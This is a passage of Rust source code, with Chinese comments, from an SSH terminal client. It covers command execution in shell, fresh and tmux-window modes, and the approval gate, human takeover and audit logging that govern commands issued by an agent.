                            integration_present: false,
                            prompt_ready,
                            host_setting: false,
                        },
                    });
                }
                if cancel.is_cancelled() {
                    return Err(Error::Cancelled);
                }
                tokio::time::sleep(Duration::from_millis(50)).await;
            }
        }

        // 等待块空闲（人类正在交互程序中时不得写入）
        let idle_deadline = Instant::now() + Duration::from_secs(5);
        loop {
            {
                let s = self.screen.lock().await;
                if !s.blocks.has_open_block() {
                    break;
                }
            }
            if Instant::now() >= idle_deadline {
                return Err(Error::ExecTimeout);
            }
            if cancel.is_cancelled() {
                return Err(Error::Cancelled);
            }
            tokio::time::sleep(Duration::from_millis(30)).await;
        }

        // 人类输入优先（agent 路径）：块空闲只保证上一条命令已收口；人类可能正在
        // 敲半行命令（还没回车，块尚未开启），此刻写入 Agent 命令会把两段拼成一条。
        // 等最近一次人类输入静默 HUMAN_INPUT_PRIORITY_WINDOW 再登记写入（可取消）。
        if !actor.is_human() {
            loop {
                let wait = {
                    let last = *self.last_human_input.lock().await;
                    match last {
                        Some(t) => HUMAN_INPUT_PRIORITY_WINDOW
                            .checked_sub(t.elapsed())
                            .unwrap_or_default(),
                        None => Duration::ZERO,
                    }
                };
                if wait.is_zero() {
                    break;
                }
                if cancel.is_cancelled() {
                    return Err(Error::Cancelled);
                }
                tokio::time::sleep(wait).await;
            }
        }

        // 登记：键入归因 + 捕获 + 受管 exec_id。
        // 登记用原 UTF-8（屏态吃的是泵侧解码后的回显），写线上的才是编码字节（GBK）。
        let mut text = cmd.trim_end().to_string();
        text.push('\r');
        // 前一 exec 的重绘尾窗未收口（Windows 流序：文本可晚于 D 到达）→ 等收口
        //（B 或 pump 静默兜底），上限 1s；否则串行 exec 会互相截断前者的输出尾部。
        if self.screen.lock().await.capture_tail_busy() {
            let quiet_deadline = Instant::now() + Duration::from_secs(1);
            while self.screen.lock().await.capture_tail_busy() {
                if Instant::now() >= quiet_deadline {
                    self.screen.lock().await.flush_stale_capture(Duration::ZERO);
                    break;
                }
                tokio::time::sleep(Duration::from_millis(20)).await;
            }
        }
        // arm + 登记 + 订阅同锁完成后再写线：D 可在本函数返回前到达（本地 ConPTY
        // 毫秒级往返），订阅晚于通知 = 通知丢失（等待落到 exec 超时）。
        let mut cap_rx = {
            let mut s = self.screen.lock().await;
            s.arm_capture(exec_id);
            s.register_outgoing(text.as_bytes(), source_of(actor));
            s.subscribe_capture()
        };
        self.channel
            .write(&crate::charset::encode(self.host.charset, &text))
            .await?;

        self.running.lock().unwrap().insert(
            exec_id.clone(),
            RunningExec {
                mode: ExecMode::Shell,
                cancel: cancel.clone(),
                started,
            },
        );

        tokio::select! {
            r = async {
                loop {
                    match cap_rx.recv().await {
                        Ok(id) if id == *exec_id => return Ok::<(), Error>(()),
                        Ok(_) => continue,
                        Err(broadcast::error::RecvError::Lagged(_)) => continue,
                        Err(broadcast::error::RecvError::Closed) => return Err(Error::SessionClosed),
                    }
                }
            } => { r?; }
            _ = tokio::time::sleep_until(tokio::time::Instant::from_std(deadline)) => {
                return Err(Error::ExecTimeout); // 命令继续在远端跑（人类可见），不谎报已停
            }
            _ = cancel.cancelled() => return Err(Error::Cancelled),
        }

        let (raw_out, exit_code) = {
            let mut s = self.screen.lock().await;
            let raw = s.take_capture(exec_id).unwrap_or_default();
            let exit = s.blocks.last_blocks(1).last().and_then(|b| {
                if b.exec_id.as_deref() == Some(exec_id.as_str()) {
                    b.exit_code
                } else {
                    None
                }
            });
            (raw, exit)
        };
        self.running.lock().unwrap().remove(exec_id);
        self.live_execs.lock().unwrap().remove(exec_id);

        let cap = opts.output_cap.unwrap_or(DEFAULT_OUTPUT_CAP);
        let mut text = term_core::strip_ansi(&raw_out);
        // bash 将 PS0/PS1 的 \[ \]（readline 忽略标记）展开为 \x01/\x02 随输出发出，
        // 对 MCP/UI 消费者是纯噪音（简报与命令框已各自清洗，此处统一收口）
        if text.contains(['\x01', '\x02']) {
            text = text.replace(['\x01', '\x02'], "");
        }
        // Windows ConPTY 重绘流序下回显行混进捕获窗（快路径 echo 也在 C 之后、慢路径
        // 整帧在 D 之后）：已知命令文本自门控剥离首处回显——unix 流序回显在 C 之前，
        // find 不到即无操作，语义逐字节不变。
        let cmd_echo = cmd.trim_end();
        if !cmd_echo.is_empty() {
            if let Some(idx) = text.find(cmd_echo) {
                text = text[idx + cmd_echo.len()..]
                    .trim_start_matches(['\r', '\n'])
                    .to_string();
            }
        }
        // 注入片段回显自门控：慢登录主机上片段多行回显与清屏后的 ConPTY 重绘会
        // 落进首命令捕获窗（本机 sshd+Git-bash 实证："fi"/"> fi" 在捕获头）——
        // 与 cmd_echo 同一「已知 outgoing 文本」门控哲学：只删捕获头部与注入
        // 片段行逐字一致（或行首延续提示符）的行。
        if self.host.shell_integration == Some(true) && text.contains('\n') {
            // 门控清单 = sh 片段 + 探针行 + fish 补写片段（三者都可能以注入回显
            // 形态落进首命令捕获头；按行 trim 后逐字比对剥离）
            let snippet_lines: Vec<String> = crate::ssh_integration_snippet()
                .lines()
                .chain(crate::SSH_SHELL_PROBE.lines())
                .chain(crate::ssh_fish_integration_snippet().lines())
                // tmux 联动：主机启动命令的回显同样落进首命令捕获窗，一并门控
                .chain(self.host.startup_command.as_deref().unwrap_or("").lines())
                .map(|l| l.trim().to_string())
                .filter(|l| !l.is_empty())
                .collect();
            loop {
                let trimmed = text.trim_start_matches(['\r', '\n']);
                let Some(line_end) = trimmed.find('\n') else {
                    break;
                };
                let mut line = trimmed[..line_end].trim_end().to_string();
                if let Some(stripped) = line.strip_prefix("> ") {
                    // 延续提示符后保留着片段源码缩进（fish 函数体全带两空格），
                    // 与 trim 过的门控行比对前须再去前导空白（审查轮 P2）
                    line = stripped.trim_start().to_string();
                }
                if !line.is_empty() && snippet_lines.iter().any(|s| *s == line) {
                    text = trimmed[line_end..].to_string();
                } else {
                    break;
                }
            }
        }
        let (owned, truncated) = truncate_utf8(&text, cap);
        let text = owned;
        let (has_binary, text) = sanitize_utf8(&text);

        Ok(ExecResult {
            exec_id: exec_id.clone(),
            exit_code,
            stdout: text,
            stderr: String::new(), // PTY 合并流：stderr 与 stdout 同源（L1 §3.1 如实标注）
            has_binary,
            truncated,
            duration: started.elapsed(),
            approval: trace,
        })
    }

    /// Fresh 模式执行（独立通道；真实退出码；镜像回放）。
    async fn run_fresh(
        &self,
        actor: &Actor,
        exec_id: &ExecId,
        cmd: &str,
        opts: &ExecOpts,
        deadline: std::time::Instant,
        cancel: CancellationToken,
        trace: ApprovalTrace,
        started: Instant,
    ) -> Result<ExecResult> {
        self.running.lock().unwrap().insert(
            exec_id.clone(),
            RunningExec {
                mode: ExecMode::Fresh,
                cancel: cancel.clone(),
                started,
            },
        );
        let outcome = self.channel.exec_fresh(cmd, opts, deadline, &cancel).await;
        self.running.lock().unwrap().remove(exec_id);
        self.live_execs.lock().unwrap().remove(exec_id);
        let outcome = outcome?;

        // 镜像回放桥：Fresh 结果写回屏幕，带 Agent 标注（L1 §3.1 不可省略）。
        // 经线性化点：回放字节与传输字节同一 seq/重放环/订阅广播机制（rev-r11 发现 1 修复）
        {
            let client = match actor {
                Actor::Agent { client_id } => Some(client_id.clone()),
                _ => None,
            };
            let stdout = String::from_utf8_lossy(&outcome.stdout).into_owned();
            let stderr = String::from_utf8_lossy(&outcome.stderr).into_owned();
            let exit = outcome.exit_code.unwrap_or(-1);
            self.feed_output_fn(|s| {
                s.replay_fresh(cmd, client.as_deref(), &stdout, &stderr, exit, exec_id)
            })
            .await;
        }

        if cancel.is_cancelled() {
            return Err(Error::Cancelled);
        }
        if !outcome.completed {
            return Err(Error::ExecTimeout);
        }

        let cap = opts.output_cap.unwrap_or(DEFAULT_OUTPUT_CAP);
        let conv = |bytes: &[u8]| -> (bool, String, bool) {
            let text = String::from_utf8_lossy(bytes).into_owned();
            let (text, truncated) = truncate_utf8(&text, cap);
            let (has_binary, text) = sanitize_utf8(&text);
            (has_binary, text, truncated)
        };
        let (so_bin, so, so_trunc) = conv(&outcome.stdout);
        let (se_bin, se, se_trunc) = conv(&outcome.stderr);

        Ok(ExecResult {
            exec_id: exec_id.clone(),
            exit_code: outcome.exit_code,
            stdout: so,
            stderr: se,
            has_binary: so_bin || se_bin,
            truncated: so_trunc || se_trunc,
            duration: started.elapsed(),
            approval: trace,
        })
    }

    /// tmux 联动二（Agent 分窗）：Shell 模式在已 attach 的会话上的执行基座。
    /// 命令落进 attach 会话的 `tinyssh-agent` 专用窗口（`-d` 不切换用户视角），
    /// 输出经 tee 落盘、rc 文件的 mv 出现为完成信号；收割走 `RC=/OUT` 分隔协议。
    /// 与 run_fresh 的关键差异：**不镜像回放屏幕**——旁观靠 tmux 窗口本身，
    /// 往用户当前窗口回放反而是污染（设计使然，非遗漏）。
    async fn run_tmux_window(
        self: &Arc<Self>,
        exec_id: &ExecId,
        cmd: &str,
        opts: &ExecOpts,
        deadline: std::time::Instant,
        cancel: CancellationToken,
        trace: ApprovalTrace,
        started: Instant,
        tmux_session: &str,
    ) -> Result<ExecResult> {
        self.running.lock().unwrap().insert(
            exec_id.clone(),
            RunningExec {
                mode: ExecMode::Shell,
                cancel: cancel.clone(),
                started,
            },
        );
        let r = self
            .tmux_window_inner(
                exec_id,
                cmd,
                opts,
                deadline,
                cancel.clone(),
                trace,
                started,
                tmux_session,
            )
            .await;
        self.running.lock().unwrap().remove(exec_id);
        self.live_execs.lock().unwrap().remove(exec_id);
        r
    }

    async fn tmux_window_inner(
        self: &Arc<Self>,
        exec_id: &ExecId,
        cmd: &str,
        opts: &ExecOpts,
        deadline: std::time::Instant,
        cancel: CancellationToken,
        trace: ApprovalTrace,
        started: Instant,
        tmux_session: &str,
    ) -> Result<ExecResult> {
        const TMUX_AGENT_WINDOW: &str = "tinyssh-agent";
        let version = self.tmux.lock().unwrap().version.clone();
        let sel = crate::SessionManager::tmux_selector(version.as_deref(), tmux_session);
        let uid = uuid::Uuid::new_v4().simple();
        let out = format!("/tmp/.tinyssh-agent-{uid}.out");
        let rc = format!("/tmp/.tinyssh-agent-{uid}.rc");

        // 1) 建窗。先 kill 同名陈尸窗（崩溃遗留；exec_slot 串行保证不会误杀
        // 在跑的窗口），`-d` 保证用户当前窗口不被切换（零打扰的核心）。
        let shell_cmd = tmux_window_shell(cmd, &out, &rc);
        let create = format!(
            "tmux kill-window -t {} 2>/dev/null; tmux new-window -d -t {} -n {TMUX_AGENT_WINDOW} {}",
            sh_single_quote(&format!("{sel}:{TMUX_AGENT_WINDOW}")),
            sh_single_quote(&sel),
            sh_single_quote(&format!("sh -c {}", sh_single_quote(&shell_cmd))),
        );
        let created = crate::SessionManager::tmux_exec(self, &create, 4096).await;
        match &created {
            Some((_, Some(0))) => {}
            _ => {
                // tmux 不可用/attach 会话已亡/服务器重启——如实回到联动前的
                // 语义（ShellIntegrationUnavailable，工具表指引模型改走 fresh）。
                return Err(Error::ShellIntegrationUnavailable {
                    available: session_api::ShellCapability {
                        integration_present: false,
                        prompt_ready: false,
                        host_setting: self.host.shell_integration == Some(true),
                    },
                });
            }
        }

        // 2) 轮询完成信号（400ms 一拍）：rc 文件出现 = tee 已退、输出完整。
        // cancel（cancel_exec/接管作废）与超时都清窗终止命令——超时谎报已停
        // 是 run_shell 明令禁止的（此处窗口真的被 kill，如实）。
        let poll = format!("test -f {}", sh_single_quote(&rc));
        loop {
            if cancel.is_cancelled() || Instant::now() >= deadline {
                let cleanup = format!(
                    "tmux kill-window -t {} 2>/dev/null; rm -f {} {} {}",
                    sh_single_quote(&format!("{sel}:{TMUX_AGENT_WINDOW}")),
                    sh_single_quote(&out),
                    sh_single_quote(&rc),
                    sh_single_quote(&format!("{rc}.tmp")),
                );
                let _ = crate::SessionManager::tmux_exec(self, &cleanup, 256).await;
                if cancel.is_cancelled() {
                    return Err(Error::Cancelled);
                }
                return Err(Error::ExecTimeout);
            }
            tokio::time::sleep(std::time::Duration::from_millis(400)).await;
            if let Some((_, Some(0))) = crate::SessionManager::tmux_exec(self, &poll, 64).await {
                break;
            }
        }

        // 3) 收割：`RC=<code>\nOUT\n<原样输出>`。cat 后即删——协议头保证输出
        // 任意字节（无尾换行/含分隔串）都不粘连。cap 留协议头余量。
        let reap = format!(
            "printf 'RC='; cat {}; printf '\\nOUT\\n'; cat {}; rm -f {} {}",
            sh_single_quote(&rc),
            sh_single_quote(&out),
            sh_single_quote(&rc),
            sh_single_quote(&out),
        );
        let cap = opts.output_cap.unwrap_or(DEFAULT_OUTPUT_CAP);
        // 收割失败路径同样要清尾：out/rc 文件对只在成功 reap 的 rm 里删——
        // 通道死/协议不匹配时残留会一直躺在远端 /tmp（下次执行用新 uid 不覆盖）。
        let text = match crate::SessionManager::tmux_exec(self, &reap, cap + 64).await {
            Some((t, _)) => t,
            None => {
                let cleanup = format!(
                    "rm -f {} {} {} 2>/dev/null",
                    sh_single_quote(&out),
                    sh_single_quote(&rc),
                    sh_single_quote(&format!("{rc}.tmp")),
                );
                let _ = crate::SessionManager::tmux_exec(self, &cleanup, 64).await;
                return Err(Error::InvalidInput(
                    "tmux 专窗执行完成但收割失败（通道异常）".into(),
                ));
            }
        };
        let Some((stdout, exit_code)) = split_tmux_exec_out(&text) else {
            let cleanup = format!(
                "rm -f {} {} {} 2>/dev/null",
                sh_single_quote(&out),
                sh_single_quote(&rc),
                sh_single_quote(&format!("{rc}.tmp")),
            );
            let _ = crate::SessionManager::tmux_exec(self, &cleanup, 64).await;
            return Err(Error::InvalidInput(
                "tmux 专窗执行收割文本不符合协议（远端异常）".into(),
            ));
        };
        let conv = |s: String| -> (bool, String, bool) {
            let (text, truncated) = truncate_utf8(&s, cap);
            let (has_binary, text) = sanitize_utf8(&text);
            (has_binary, text, truncated)
        };
        let (so_bin, so, so_trunc) = conv(stdout);
        Ok(ExecResult {
            exec_id: exec_id.clone(),
            exit_code: Some(exit_code),
            stdout: so,
            // 2>&1 已合流；stderr 通道恒空（模型侧与 Fresh 合流语义一致）
            stderr: String::new(),
            has_binary: so_bin,
            truncated: so_trunc,
            duration: started.elapsed(),
            approval: trace,
        })
    }

    /// C9（R43）：协作 admission 的会话侧包装——**仅** Agent 受此门（人类是主权者，
    /// 不经协作 gate）。停用/停用中/停用失败一律 `CollabDisabled`。
    fn admit_agent_actor(&self, actor: &Actor) -> Result<()> {
        match actor {
            Actor::Human => Ok(()),
            // 内置 Agent 由本进程模型配置驱动，不受 MCP 协作 admission 门约束；
            // 外部 Agent 仍按协作状态放行/拒绝。
            Actor::Agent { client_id } => self.center.admit_agent(client_id),
        }
    }

    /// exec 管线（SessionApi::exec 的实现体）。
    pub async fn exec(
        self: &Arc<Self>,
        actor: &Actor,
        cmd: &str,
        opts: ExecOpts,
    ) -> Result<ExecResult> {
        // ③ 执行记录：包住全路径（含审批拒绝/超时/危险拦截等早退），失败吞——
        // 记录不得使动作失败。人类动作同样入记录（agent_id=None 侧可辨）。
        let started = Instant::now();
        let mode_dbg = format!("{:?}", opts.mode);
        let r = self.exec_inner(actor, cmd, opts).await;
        let (status, exit_code, output) = match &r {
            Ok(res) => ("ok", res.exit_code, Some(res.stdout.as_str())),
            Err(Error::ApprovalDenied { reason }) => match reason {
                DeniedReason::Denied => ("denied", None, None),
                DeniedReason::ApprovalTimeout => ("timeout", None, None),
                DeniedReason::DangerousPattern => ("dangerous", None, None),
            },
            Err(Error::Cancelled) => ("cancelled", None, None),
            Err(_) => ("error", None, None),
        };
        self.record_action(
            actor,
            tinyssh_records::RecordKind::Exec,
            cmd,
            status,
            exit_code,
            Some(started.elapsed()),
            output,
            serde_json::json!({ "mode": mode_dbg }),
        );
        r
    }

    /// ③ 动作记录（exec/传输/转发共用出口）：输出摘录截断 + 脱敏后入库。
    pub(crate) fn record_action(
        self: &Arc<Self>,
        actor: &Actor,
        kind: tinyssh_records::RecordKind,
        summary: &str,
        status: &str,
        exit_code: Option<i32>,
        duration: Option<Duration>,
        output: Option<&str>,
        meta: serde_json::Value,
    ) {
        let ev = tinyssh_records::RecordEvent {
            seq: 0,
            ts: chrono::Utc::now(),
            kind,
            session_id: Some(self.id.clone()),
            agent_id: match actor {
                Actor::Agent { client_id } => Some(client_id.clone()),
                Actor::Human => None,
            },
            summary: summary.to_string(),
            status: status.to_string(),
            exit_code,
            duration_ms: duration.map(|d| d.as_millis() as u64),
            output_excerpt: output
                .map(|o| tinyssh_records::redact::excerpt(o, tinyssh_records::OUTPUT_EXCERPT_CAP)),
            meta,
        };
        let _ = self.center.records.append(ev);
    }

    async fn exec_inner(
        self: &Arc<Self>,
        actor: &Actor,
        cmd: &str,
        opts: ExecOpts,
    ) -> Result<ExecResult> {
        if cmd.trim().is_empty() {
            return Err(Error::InvalidInput("empty command".into()));
        }
        // tmux 联动二（Agent 分窗）：会话 attach 在 tmux 里时外壳已被 tmux client
        // 取代、OSC 133 不再回流，Shell 模式原本必然 ShellIntegrationUnavailable。
        // 此时不拒绝，改把命令落进 attach 会话的专用窗口（tinyssh-agent）执行：
        // 用户切过去可旁观、当前窗口零污染、断线命令不死（tmux 服务端托管）。
        // 仅 SSH 会话且确已 attach 才分流；未 attach 的世界一行行为不变。
        let tmux_target = if opts.mode == ExecMode::Shell && self.kind == "ssh" {
            self.tmux_view.lock().unwrap().session.clone()
        } else {
            None
        };
        // 1) 控制权与重确认检查（人类是主权者，永不被拦；限制只作用于 Agent）
        let reconfirm_verify = {
            let owner = *self.owner.lock().await;
            let state = *self.state.lock().await;
            if owner == ControlOwner::Human && !actor.is_human() {
                return Err(Error::ControlTakenByHuman);
            }
            if state == SessionState::Reconfirming && !actor.is_human() && !is_whitelisted(cmd) {
                return Err(Error::ReconfirmingPending);
            }
            state == SessionState::Reconfirming && is_whitelisted(cmd)
        };

        let exec_id = format!("e-{}", uuid::Uuid::new_v4());
        let cancel = CancellationToken::new();
        self.live_execs
            .lock()
            .unwrap()
            .insert(exec_id.clone(), cancel.clone());

        // 2) 串行队列（背压：超上限立即 QueueBusy）
        let pos = self.queue_waiters.fetch_add(1, Ordering::SeqCst) + 1;
        if pos > MAX_EXEC_QUEUE {
            self.queue_waiters.fetch_sub(1, Ordering::SeqCst);
            self.live_execs.lock().unwrap().remove(&exec_id);
            return Err(Error::QueueBusy {
                position: pos as u32,
            });
        }
        self.pending.lock().unwrap().push(exec_id.clone());
        let gen_at_entry = self.generation.load(Ordering::SeqCst);
        let _slot = self.exec_slot.lock().await;
        self.queue_waiters.fetch_sub(1, Ordering::SeqCst);
        self.pending.lock().unwrap().retain(|e| e != &exec_id);
        if self.generation.load(Ordering::SeqCst) != gen_at_entry {
            self.live_execs.lock().unwrap().remove(&exec_id);
            return Err(Error::VoidedByHandback {
                brief: self.gen_brief().await,
            });
        }
        // C9（R43）：排队等槽期间协作被停用 → 本动作作废（连审批卡都不生成）。
        if let Err(e) = self.admit_agent_actor(actor) {
            self.live_execs.lock().unwrap().remove(&exec_id);
            return Err(e);
        }
        let _cancel_guard = CancelOnDrop(exec_id.clone(), cancel.clone(), &self.live_execs);

        // 3) 审批门（ADR-5：核心层强制；人类短路）
        let started = Instant::now();
        let mut effective_cmd = cmd.to_string();
        let mut edited_cmd: Option<String> = None;
        let trace = match actor {
            Actor::Human => ApprovalTrace {
                approval_id: None,
                outcome: ApprovalOutcome::HumanActor,
            },
            Actor::Agent { client_id } => {
                // 重确认白名单：内置只读核实命令，不进审批（核心自动判定完成）
                if reconfirm_verify {
                    ApprovalTrace {
                        approval_id: None,
                        outcome: ApprovalOutcome::Auto,
                    }
                } else {
                    let eval = self.center.engine.evaluate(client_id, &effective_cmd);
                    match eval.verdict {
                        tinyssh_approval::SegmentVerdict::Dangerous => {
                            self.center.audit.append(
                                actor,
                                "exec_denied",
                                Some(&self.id),
                                Some(&effective_cmd),
                                serde_json::json!({"reason": "dangerous_pattern"}),
                                None,
                            )?;
                            return Err(Error::ApprovalDenied {
                                reason: DeniedReason::DangerousPattern,
                            });
                        }
                        tinyssh_approval::SegmentVerdict::AutoAllow => ApprovalTrace {
                            approval_id: None,
                            outcome: ApprovalOutcome::Auto,
                        },
                        tinyssh_approval::SegmentVerdict::NeedsApproval => {
                            // ② 自主模式：人类按 Agent 显式授权期间跳过逐条审批。
                            // deny 名单已在上面 Dangerous 分支硬拦（先于本分支）；
                            // 传输仍逐条审批；记录/审计照常（本动作 outcome=Autonomous 可辨）。
                            if self.center.autonomy_active(client_id) {
                                ApprovalTrace {
                                    approval_id: None,
                                    outcome: ApprovalOutcome::Autonomous,
                                }
                            } else {
                                let (t, edited) = self
                                    .wait_approval(
                                        actor,
                                        client_id,
                                        &exec_id,
                                        &effective_cmd,
                                        &eval,
                                        true,
                                        opts.mode == ExecMode::Fresh,
                                        tmux_target
                                            .as_deref()
                                            .map(|_| "【tmux：命令将进远端专属窗口（tinyssh-agent）执行，不延续当前终端现场】"),
                                        cancel.clone(),
                                    )
                                    .await?;
                                edited_cmd = edited;
                                t
                            }
                        }
                    }
                }
            }
        };
        if let Some(c) = edited_cmd {
            effective_cmd = c;
        }

        // 4) 开始前再查作废（已批准未开始 → 同样作废）
        if self.generation.load(Ordering::SeqCst) != gen_at_entry {
            return Err(Error::VoidedByHandback {
                brief: self.gen_brief().await,
            });
        }
        // 审批期间人类可能接管、会话可能重连进入 Reconfirming：批准的是批准时的
        // 现场，现场已变则非人类动作一律作废（与入口门同口径）。唯一放行的是重确认
        // 核实本身：入口即在重确认态、命令在白名单内（reconfirm_verify，不进审批）
        // 的只读命令，正是拿来核实新现场的，执行成功即据此退出重确认（L1 §3.1）。
        // Connected 下提交、审批期间才进入重确认的动作不在此列——reconfirm_verify
        // 为假，批准的不是新现场，照旧作废。
        if !actor.is_human() {
            let owner = *self.owner.lock().await;
            let state = *self.state.lock().await;
            if owner == ControlOwner::Human {
                return Err(Error::ControlTakenByHuman);
            }
            if state == SessionState::Reconfirming && !reconfirm_verify {
                return Err(Error::ReconfirmingPending);
            }
        }
        // C9（R43）：执行开始前复核协作 admission——停用期间（含排队/审批期间被停用）
        // 的 Agent 动作在此作废，不因排队或旧批准继续执行（§9 line 562-568）。
        self.admit_agent_actor(actor)?;
        if cancel.is_cancelled() {
            return Err(Error::Cancelled);
        }

        // 5) 执行
        let timeout_d = opts.timeout.unwrap_or(DEFAULT_EXEC_TIMEOUT);
        let deadline = Instant::now() + timeout_d;
        let result = match opts.mode {
            ExecMode::Shell => {
                if let Some(sess) = &tmux_target {
                    self.run_tmux_window(
                        &exec_id,
                        &effective_cmd,
                        &opts,
                        deadline,
                        cancel.clone(),
                        trace.clone(),
                        started,
                        sess,
                    )
                    .await
                } else {
                    self.run_shell(
                        actor,
                        &exec_id,
                        &effective_cmd,
                        &opts,
                        deadline,
                        cancel.clone(),
                        trace.clone(),
                        started,
                    )
                    .await
                }
            }
            ExecMode::Fresh => {
                self.run_fresh(
                    actor,
                    &exec_id,
                    &effective_cmd,
                    &opts,
                    deadline,
                    cancel.clone(),
                    trace.clone(),
                    started,
                )
                .await
            }
        };

        // 6) 重确认推进：人类任意成功命令 / Agent 只读白名单 → 退出 Reconfirming。
        // 必须 emit State：否则 UI 只能等 3s 轮询，标签红点会滞后甚至看起来不消失。
        if result.is_ok() && reconfirm_done(actor, &effective_cmd) {
            self.complete_reconfirm().await;
        }

        // 7) 审计
        let audit_payload = match &result {
            Ok(r) => serde_json::json!({
                "exit_code": r.exit_code, "duration_ms": r.duration.as_millis() as u64,
                "truncated": r.truncated, "mode": format!("{:?}", opts.mode),
                "autonomous": matches!(trace.outcome, ApprovalOutcome::Autonomous),
            }),
            Err(e) => serde_json::json!({
                "error": e.to_string(),
                "autonomous": matches!(trace.outcome, ApprovalOutcome::Autonomous),
            }),
        };
        let _ = self.center.audit.append(
            actor,
            "exec",
            Some(&self.id),
            Some(&effective_cmd),
            audit_payload,
            trace.approval_id.as_deref(),
        );

        result
    }

    /// 创建并等待审批决策（120s 超时 → ApprovalTimeout；接管 → Voided）。
    /// `editable`：该卡是否支持编辑后批准（exec true；转发/传输 false——
    /// 参数无法从编辑文本回解，T44 复核中-2）。`fresh`：Fresh 模式卡标注
    /// 「不继承当前终端目录/环境」（C3 契约）。`scene_note`：场景注记追加在
    /// 卡面摘要尾部（tmux 联动二的专窗执行同属「不延续现场」，如实标注）。
    pub async fn wait_approval(
        &self,
        actor: &Actor,
        client_id: &AgentClientId,
        _exec_id: &ExecId,
        cmd: &str,
        eval: &tinyssh_approval::Evaluation,
        editable: bool,
        fresh: bool,
        scene_note: Option<&str>,
        cancel: CancellationToken,
    ) -> Result<(ApprovalTrace, Option<String>)> {
        let mut summary = target_summary(cmd);
        if fresh {
            summary.push_str("【Fresh：不继承当前终端目录/环境】");
        }
        if let Some(note) = scene_note {
            summary.push_str(note);
        }
        let item = ApprovalItem {
            id: format!("a-{}", uuid::Uuid::new_v4()),
            session_id: self.id.clone(),
            agent_id: client_id.clone(),
            command: cmd.to_string(),
            edited_command: None,
            target_summary: summary,
            segment_report: eval.segments.clone(),
            session_busy: self.screen.lock().await.blocks.has_open_block(),
            editable,
            created_at: chrono::Utc::now(),
            status: ApprovalStatus::Pending,
            attempt_id: None,
            // R42（§6.7）：请求发起时的「可用目的」快照（读取路径会再按当前目标投影刷新）。
            purpose: self.goal.lock().unwrap().clone(),
        };
        let gen_at_entry = self.generation.load(Ordering::SeqCst);
        let (tx, rx) = oneshot::channel();
        {
            let mut decisions = self.center.decisions.lock().unwrap();
            decisions.insert(item.id.clone(), tx);
        }
        {
            let mut items = self.center.items.lock().unwrap();
            items.insert(item.id.clone(), item.clone());
            evict_approval_items(&mut items, APPROVAL_ITEMS_CAP);
        }
        if let Err(e) = self.center.vault.save_approval(&item) {
            tracing::warn!("save approval: {e}");
        }
        let _ = self
            .center
            .approvals_tx
            .send(ApprovalEvent::New(item.clone()));
        let _ = self.center.audit.append(
            actor,
            "approval_requested",
            Some(&self.id),
            Some(cmd),
            serde_json::json!({"segments": eval.segments}),
            Some(&item.id),
        );

        // 卡片登记与代际捕获之间发生接管 → 登记后复查一次，即时作废返回
        // （否则该请求会空等到 120s 超时而非立即 VoidedByHandback）
        if self.generation.load(Ordering::SeqCst) != gen_at_entry {
            let _ = self.void_pending_approval(&item.id, "takeover");
            self.forget_decision(&item.id);
            return Err(Error::VoidedByHandback {
                brief: self.gen_brief().await,
            });
        }
        let decision: DecisionMsg = tokio::select! {
            r = rx => match r {
                Ok(msg) => msg,
                Err(_) => return Err(Error::Storage("decision channel dropped".into())),
            },
            _ = tokio::time::sleep(DEFAULT_APPROVAL_TIMEOUT) => {
                self.mark_status(&item.id, ApprovalStatus::Timeout);
                self.forget_decision(&item.id);
                // 超时也必须持久化 + 推 Updated：此前只改内存表，FE 依赖 3s 轮询
                // 才看到卡片消失，重启后甚至可能回读成 Pending；审批卡没有任何
                // 「已超时」的即时反馈，用户以为按钮只是消失了。
                let timed_out = self.center.items.lock().unwrap().get(&item.id).cloned();
                if let Some(mut it) = timed_out {
                    it.status = ApprovalStatus::Timeout;
                    let _ = self.center.vault.save_approval(&it);
                    let _ = self.center.approvals_tx.send(ApprovalEvent::Updated(it));
                }
                return Err(Error::ApprovalDenied { reason: DeniedReason::ApprovalTimeout });
            }
            _ = cancel.cancelled() => {
                // 取消（cancel_exec）与 timeout/接管同责收尾（审计 R4）：不置 Voided
                // 则卡片永久 Pending、decisions 的 oneshot 滞留，人类后续决定报
                // "receiver dropped" 且卡仍是 Pending
                self.mark_status(&item.id, ApprovalStatus::Voided);
                self.forget_decision(&item.id);
                let voided_item = self.center.items.lock().unwrap().get(&item.id).cloned();
                if let Some(mut it) = voided_item {
                    it.status = ApprovalStatus::Voided;
                    let _ = self.center.vault.save_approval(&it);
                    let _ = self.center.approvals_tx.send(ApprovalEvent::Updated(it));
                }
                return Err(Error::Cancelled);
            }
            // 接管发生 → 本请求作废（含待审批卡片）
            _ = async {
                loop {
                    if self.generation.load(Ordering::SeqCst) != gen_at_entry { break; }
                    tokio::time::sleep(Duration::from_millis(20)).await;
                }
            } => {
                let _ = self.void_pending_approval(&item.id, "takeover");
                self.forget_decision(&item.id);
                return Err(Error::VoidedByHandback { brief: self.gen_brief().await });
            }
        };

        // C9（R43）：批准（**含编辑后批准**）后、执行前复核 admission——停用期间
        // 已批准未执行的请求作废（不因旧审批决定继续执行）。两臂对称：只挡直接
        // 批准会漏掉「保存并批准」（ApproveEdited）这条 UI 可达路径。
        if matches!(
            decision,
            DecisionMsg::Decide(Decision::Approve)
                | DecisionMsg::Decide(Decision::ApproveEdited(_))
        ) {
            if let Err(e) = self.admit_agent_actor(actor) {
                self.mark_status(&item.id, ApprovalStatus::Voided);
                self.forget_decision(&item.id);
                let snap = self.center.items.lock().unwrap().get(&item.id).cloned();
                if let Some(mut it) = snap {
                    it.status = ApprovalStatus::Voided;
                    let _ = self.center.vault.save_approval(&it);
                    let _ = self.center.approvals_tx.send(ApprovalEvent::Updated(it));
                }
                return Err(e);
            }
        }
        match decision {
            DecisionMsg::Decide(Decision::Approve) => {
                self.mark_status(&item.id, ApprovalStatus::Approved);
                Ok((
                    ApprovalTrace {
                        approval_id: Some(item.id),
                        outcome: ApprovalOutcome::Approved,
                    },
                    None,
                ))
            }
            DecisionMsg::Decide(Decision::ApproveEdited(c)) => {
                if !self.center.engine.is_editable_decision(client_id, &c) {
                    self.mark_status(&item.id, ApprovalStatus::Denied);
                    return Err(Error::ApprovalDenied {
                        reason: DeniedReason::DangerousPattern,
                    });
                }
                self.mark_edited(&item.id, &c);
                Ok((
                    ApprovalTrace {
                        approval_id: Some(item.id),
                        outcome: ApprovalOutcome::ApprovedEdited,
                    },
                    Some(c),
                ))
            }
            DecisionMsg::Decide(Decision::Deny) => {
                self.mark_status(&item.id, ApprovalStatus::Denied);
                let _ = self.center.audit.append(
                    actor,
